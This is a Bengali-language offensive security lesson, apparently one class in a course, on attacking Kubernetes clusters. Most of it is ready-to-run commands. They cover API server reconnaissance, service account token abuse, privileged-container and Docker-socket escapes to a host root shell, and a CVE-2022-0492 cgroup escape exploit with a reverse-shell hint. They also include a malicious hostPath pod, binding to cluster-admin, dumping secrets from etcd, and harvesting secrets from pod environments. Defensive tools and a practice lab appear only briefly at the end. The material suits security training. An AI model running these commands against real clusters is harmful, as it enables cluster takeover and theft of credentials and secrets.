# ক্লাস ১৮: Kubernetes Security — Container Escape ও Cluster Takeover ⚓

> **লেভেল:** Elite | **প্রয়োজনীয় জ্ঞান:** Docker, Linux, Cloud basics

---

## 🎯 এই ক্লাসে যা শিখবেন

- Kubernetes architecture ও attack surface
- Container escape techniques
- Kubernetes API Server exploitation
- Service Account token abuse
- Privilege escalation to cluster-admin
- Lateral movement ও data exfiltration

---

## ১. Kubernetes Architecture

```
K8s Cluster:
├── Control Plane
│   ├── API Server (kubectl এর gateway)
│   ├── etcd (সব state store — secrets এখানে!)
│   ├── Scheduler
│   └── Controller Manager
│
└── Worker Nodes
    ├── kubelet (API server থেকে instruction নেয়)
    ├── kube-proxy (networking)
    └── Pods → Containers

Service Account = Pod এর identity (AWS IAM role মতো)
Secret = API keys, passwords, TLS certs
ConfigMap = Non-sensitive config
```

---

## ২. API Server Reconnaissance

```bash
# ─── Exposed API Server খুঁজুন ────────────────────────────
nmap -p 6443,8080,8443 TARGET_IP
# 6443 → K8s API Server (HTTPS)
# 8080 → Insecure API (should NOT be open!)
# 2379 → etcd (VERY sensitive!)

# ─── Anonymous access চেক করুন ────────────────────────────
curl -k https://TARGET:6443/api/v1/pods  # No auth header
curl -k https://TARGET:6443/api/v1/secrets

# ─── kubectl দিয়ে ────────────────────────────────────────
kubectl --server=https://TARGET:6443 --insecure-skip-tls-verify \
  get pods --all-namespaces

# kubeconfig extract করুন:
kubectl config view --raw

# ─── Automated: kube-hunter ────────────────────────────────
pip3 install kube-hunter
kube-hunter --remote TARGET_IP
kube-hunter --active TARGET_IP  # active probing
```

---

## ৩. Service Account Token Abuse

```bash
# Pod এর ভেতরে → Service Account token ব্যবহার করুন

# ─── Token location ────────────────────────────────────────
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace

# ─── API Server contact করুন ──────────────────────────────
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER=https://kubernetes.default.svc

# Pods list করুন:
curl -k -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/default/pods

# Secrets list করুন:
curl -k -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/default/secrets

# ─── kubectl pod এর ভেতরে ─────────────────────────────────
curl -LO "https://dl.k8s.io/release/$(curl -L -s https://dl.k8s.io/release/stable.txt)/bin/linux/amd64/kubectl"
chmod +x kubectl
./kubectl get pods --all-namespaces

# ─── Enumerate permissions ─────────────────────────────────
./kubectl auth can-i --list  # আমি কী করতে পারি?
./kubectl auth can-i create pods
./kubectl auth can-i get secrets
./kubectl auth can-i exec pods
```

---

## ৪. Container Escape Techniques

### Privileged Container Escape

```bash
# যদি pod privileged: true → host kernel access!

# Host filesystem mount:
fdisk -l  # host এর disks দেখুন
mkdir /tmp/host
mount /dev/sda1 /tmp/host  # host disk mount!
cat /tmp/host/etc/shadow  # host এর passwords!
chroot /tmp/host bash  # host OS তে root shell!

# Alternatively — pod এর spec এ আছে কি দেখুন:
kubectl describe pod TARGET_POD | grep -i "privileged\|hostPID\|hostNetwork"
```

### Docker Socket Mount

```bash
# /var/run/docker.sock mount করা → host এ full Docker access!
ls -la /var/run/docker.sock  # exists? → escape!

# Docker socket দিয়ে host এ container চালান:
curl -s --unix-socket /var/run/docker.sock \
  -X POST http://localhost/containers/create \
  -H "Content-Type: application/json" \
  -d '{
    "Image": "alpine",
    "Cmd": ["chroot", "/host", "bash"],
    "Mounts": [{"Type":"bind","Source":"/","Target":"/host"}],
    "HostConfig": {"Privileged": true}
  }'

# বা docker CLI যদি থাকে:
docker run -v /:/host -ti alpine chroot /host bash
# → HOST এ ROOT SHELL!
```

### Kernel Exploit (cgroup escape)

```bash
# CVE-2022-0492 — cgroup escape
# যদি SYS_ADMIN capability + non-privileged container:

# Check: capabilities আছে কি?
capsh --print | grep sys_admin

# cgroup v1 exploit:
mkdir /tmp/cgroup && mount -t cgroup -o rdma cgroup /tmp/cgroup
mkdir /tmp/cgroup/x
echo 1 > /tmp/cgroup/x/notify_on_release

# host path খুঁজুন:
HOSTPATH=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$HOSTPATH/cmd" > /tmp/cgroup/release_agent

# payload:
echo '#!/bin/bash' > /cmd
echo "id > /output" >> /cmd  # বা reverse shell
chmod a+x /cmd

# trigger:
sh -c "echo \$\$ > /tmp/cgroup/x/cgroup.procs"
cat /output  # host এ command execute হয়েছে!
```

---

## ৫. Kubernetes Privilege Escalation

```yaml
# ─── Malicious Pod তৈরি করুন (host path mount) ──────────
apiVersion: v1
kind: Pod
metadata:
  name: attacker-pod
spec:
  containers:
    - name: pwn
      image: alpine
      command: ["sleep", "infinity"]
      volumeMounts:
        - name: host-vol
          mountPath: /host
      securityContext:
        privileged: true # ← Full host access!
  volumes:
    - name: host-vol
      hostPath:
        path: / # ← Host root filesystem!
  nodeSelector:
    kubernetes.io/hostname: TARGET-NODE # specific node target
```

```bash
# Pod তৈরি করুন (যদি create pods permission থাকে):
kubectl apply -f attacker-pod.yaml

# Pod exec করুন:
kubectl exec -ti attacker-pod -- chroot /host bash
# → Host এ root!

# ─── ServiceAccount দিয়ে cluster-admin ────────────────────
# যদি ClusterRoleBinding create permission থাকে:
kubectl create clusterrolebinding owned \
  --clusterrole=cluster-admin \
  --serviceaccount=default:default
# → default service account এখন cluster-admin!
```

---

## ৬. etcd Database Exploit

```bash
# etcd = K8s এর সব data store (secrets সহ!)
# Port: 2379 (usually internal, কিন্তু misconfigured হলে open)

# etcd থেকে সব secrets:
ETCDCTL_API=3 etcdctl \
  --endpoints=https://TARGET:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get /registry/secrets --prefix --keys-only

# Secret value পড়ুন:
ETCDCTL_API=3 etcdctl get /registry/secrets/default/my-secret \
  --endpoints=https://TARGET:2379 ... | base64 -d

# Admin key পান:
ETCDCTL_API=3 etcdctl get /registry/secrets/kube-system/bootstrap-token-* --prefix
```

---

## ৭. Lateral Movement — Pod to Pod

```bash
# ─── Network Policy ছাড়া → সব pod কথা বলতে পারে! ────────

# Internal services enumerate করুন:
# K8s DNS: service.namespace.svc.cluster.local
for svc in $(kubectl get services --all-namespaces -o jsonpath="{range .items[*]}{.metadata.namespace}/{.metadata.name}\n{end}"); do
    ns=$(echo $svc | cut -d/ -f1)
    name=$(echo $svc | cut -d/ -f2)
    curl -s --max-time 2 http://$name.$ns.svc.cluster.local/ | head -5
done

# ─── Secret mount করা environments ─────────────────────────
env | grep -E "(KEY|SECRET|TOKEN|PASSWORD|CREDENTIAL)"
cat /etc/secrets/* 2>/dev/null
cat /run/secrets/* 2>/dev/null

# ─── kubectl port-forward → internal service access ───────
kubectl port-forward svc/internal-database 5432:5432
# → localhost:5432 → internal DB!
```

---

## ৮. K8s Security Tools

```bash
# kube-bench (CIS Benchmark check):
kube-bench run --targets node,master

# trivy (container image scan):
trivy image nginx:latest

# Falco (runtime threat detection):
# /etc/falco/falco_rules.yaml → rules

# Polaris (best practices audit):
polaris audit --audit-path /etc/kubernetes

# KubiScan (permission analysis):
python3 KubiScan.py -rs  # risky roles
python3 KubiScan.py -rsubs  # risky subjects

# NetworkPolicy Generator:
# network-policy-editor.sysdig.com

# Vulnerable K8s lab:
# Kubernetes Goat: github.com/madhuakula/kubernetes-goat
git clone https://github.com/madhuakula/kubernetes-goat
kubectl apply -f kubernetes-goat.yaml
```

---

## ✅ চেকলিস্ট

- [ ] K8s architecture ভালোভাবে বুঝি
- [ ] Service Account token দিয়ে API call করেছি
- [ ] Privileged container দিয়ে host এ escape করেছি
- [ ] Docker socket escape করেছি (lab)
- [ ] kube-hunter দিয়ে scan করেছি
- [ ] Malicious pod create করেছি (yaml লিখেছি)
- [ ] Kubernetes Goat challenges করেছি
- [ ] etcd exploit concept বুঝি

---

[⬅️ Class 17: Azure/GCP](class-17.md) | [🏠 হোম](README.md) | [➡️ Class 19: Active Directory Attacks](class-19.md)
